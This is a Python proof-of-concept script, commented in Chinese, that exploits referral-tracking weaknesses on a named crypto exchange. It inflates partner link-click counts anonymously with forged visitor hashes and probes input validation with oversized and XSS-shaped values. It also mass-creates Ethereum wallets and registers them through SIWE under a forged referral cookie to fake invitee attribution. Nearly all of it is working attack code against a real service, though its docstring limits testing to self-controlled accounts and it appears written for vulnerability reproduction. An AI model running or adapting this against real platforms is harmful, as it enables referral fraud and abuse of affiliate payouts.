#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
predyx 交易所（app.predyx.pro）推荐归因伪造 / 点击量注水 —— 复现脚本

背景
  POST /api/partners/link-click 无需登录即可为任意 referral code 累加 funnel 点击，
  去重只靠客户端提供的 visitorHash；服务端不校验 code 是否存在，也不校验
  visitorHash/linkKind 的长度与字符集。
  注册侧（SIWE）直接采信客户端 Cookie predyx_ref 建立邀请归属，无验证码、
  无真实点击/链接校验 → 可无限自建被邀请人。

用法
  export PREDYX_BASE=https://app.predyx.pro
  export PREDYX_CODE=<8 位 referral code>
  export PREDYX_SESSION=<上级账号 predyx_session，仅用于读计数>
  python3 predyx_referral_attribution_forge.py           # 步骤 1-4
  python3 predyx_referral_attribution_forge.py siwe 3    # 步骤 5（需 eth-account）

注意
  · requests.Session.trust_env = False：平台 mitm/记录代理会替换响应，造成假阴性
  · 所有写请求必须带 Origin: https://app.predyx.pro（客户端可控头，非认证边界）
  · 只对自控账号做验证；不要刷真实联盟用户的码
"""

import json
import os
import sys
import uuid

import requests

BASE = os.environ.get("PREDYX_BASE", "https://app.predyx.pro").rstrip("/")
ORIGIN = os.environ.get("PREDYX_ORIGIN", BASE)
CODE = os.environ.get("PREDYX_CODE", "")
SESSION = os.environ.get("PREDYX_SESSION", "")
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")


def new_session(cookie=None):
    """匿名或带 predyx_session 的会话；trust_env=False 避免代理污染。"""
    s = requests.Session()
    s.trust_env = False
    s.headers.update({
        "Origin": ORIGIN,
        "Referer": ORIGIN + "/portfolio",
        "Content-Type": "application/json",
        "Accept": "application/json",
        "User-Agent": UA,
    })
    if cookie:
        s.cookies.set("predyx_session", cookie)
    return s


# ---------------------------------------------------------------- 步骤 1-2
def read_funnel(s):
    """GET /api/partners/funnel —— 需要上级会话，按会话隔离（匿名 401）。"""
    r = s.get(f"{BASE}/api/partners/funnel", timeout=20)
    try:
        return r.status_code, r.json()
    except ValueError:
        return r.status_code, r.text[:300]


def clicked_of(js):
    for st in (js or {}).get("steps", []):
        if st.get("key") == "clicked":
            return st.get("count")
    return None


def link_click(s, code, visitor_hash, link_kind="r"):
    """POST /api/partners/link-click —— 实测匿名可达。"""
    r = s.post(f"{BASE}/api/partners/link-click", timeout=20, json={
        "code": code,
        "linkKind": link_kind,
        "visitorHash": visitor_hash,
    })
    return r.status_code, r.text.strip()[:200]


def step12(code, sess_cookie):
    anon = new_session()
    sess = new_session(sess_cookie)

    st, js = read_funnel(sess)
    base = clicked_of(js) if st == 200 else None
    print(f"[基线] GET /api/partners/funnel -> {st} clicked={base}")
    if st != 200:
        print("  [!] 无有效 predyx_session 无法核对计数；link-click 仍可单独验证（看 tracked 字段）")

    hashes = [f"CTRLHASH-{uuid.uuid4()}" for _ in range(3)]
    for h in hashes:
        print(f"[匿名写] {link_click(anon, code, h)}  hash={h[:24]}…")

    st2, js2 = read_funnel(sess)
    after = clicked_of(js2) if st2 == 200 else None
    print(f"[核对] clicked {base} -> {after}（期望 +3）")

    # 同 hash 重放：不应再增加
    print(f"[重放同 hash] {link_click(anon, code, hashes[0])}（期望 tracked:false 或 +0）")
    st3, js3 = read_funnel(sess)
    print(f"[核对] clicked -> {clicked_of(js3) if st3 == 200 else 'n/a'}（期望与上一步相同）")


# ---------------------------------------------------------------- 步骤 3-4
def step34(code):
    """输入校验探针：大小写归一 / linkKind 任意 / 超长 hash / 不存在码。"""
    anon = new_session()
    probes = [
        ("小写码", code.lower(), "r", f"CTRLHASH-{uuid.uuid4()}"),
        ("linkKind=xyz", code, "xyz", f"CTRLHASH-{uuid.uuid4()}"),
        ("5000 字符 hash", code, "r", "A" * 5000),
        ("XSS 形态 hash", code, "r", '<img src=x onerror=alert(1)>'),
        ("空 hash", code, "r", ""),
        ("不存在的码 ZZZZZZZZ", "ZZZZZZZZ", "r", f"CTRLHASH-{uuid.uuid4()}"),
    ]
    for name, c, k, h in probes:
        st, body = link_click(anon, c, h, k)
        print(f"[{name}] {st} {body}")
    print("判据：前 5 项均为 tracked:true（服务端只做 code 大写归一，"
          "无存在性/长度/字符校验；空 hash 为 tracked:false），"
          "不存在的码同样 tracked:true → 无 code 存在性校验")


# ---------------------------------------------------------------- 步骤 5
def siwe_register_with_ref(code, count=1):
    """
    自建钱包 + Cookie predyx_ref=<code> 走 SIWE 注册，把新账号挂到该码名下。
    依赖: pip install eth-account requests
    流程（字段名以 challenge 实际回显为准，不符时打印原始 JSON 再调整）：
      POST /api/auth/wallet/challenge  Cookie predyx_ref=<code>
      personal_sign(message)
      POST /api/auth/wallet/verify     Cookie predyx_ref=<code>
    """
    try:
        from eth_account import Account
        from eth_account.messages import encode_defunct
    except ImportError:
        print("需要 eth-account: pip install eth-account")
        return

    for i in range(int(count)):
        acct = Account.create()
        s = new_session()
        s.cookies.set("predyx_ref", code)

        r = s.post(f"{BASE}/api/auth/wallet/challenge", timeout=20,
                   json={"address": acct.address})
        print(f"[challenge] {r.status_code} {r.text[:300]}")
        try:
            ch = r.json()
        except ValueError:
            continue
        msg = ch.get("message") or ch.get("msg") or ch.get("siweMessage")
        if not msg:
            print("  [!] 未取到待签消息，按上面的回显调整字段名")
            continue

        signed = acct.sign_message(encode_defunct(text=msg))
        sig = signed.signature
        sig = sig.hex() if isinstance(sig, (bytes, bytearray)) else sig

        r2 = s.post(f"{BASE}/api/auth/wallet/verify", timeout=20, json={
            "address": acct.address, "message": msg, "signature": sig,
        })
        print(f"[verify] {r2.status_code} {r2.text[:300]}")

    # 用上级会话核对
    sess = new_session(SESSION)
    r3 = sess.get(f"{BASE}/api/referral/stats", timeout=20)
    print(f"[核对] GET /api/referral/stats -> {r3.status_code} {r3.text[:500]}")
    print("判据：invited_count 随每次注册递增，且列表中出现新建钱包对应的 user_id")


def main():
    if not CODE:
        print("请先 export PREDYX_CODE=<referral code>")
        return
    if len(sys.argv) > 1 and sys.argv[1] == "siwe":
        siwe_register_with_ref(CODE, sys.argv[2] if len(sys.argv) > 2 else 1)
        return
    step12(CODE, SESSION or None)
    step34(CODE)
    print("\n下一步：python3 %s siwe 3   # 自建 3 个钱包挂到该码下" % sys.argv[0])


if __name__ == "__main__":
    main()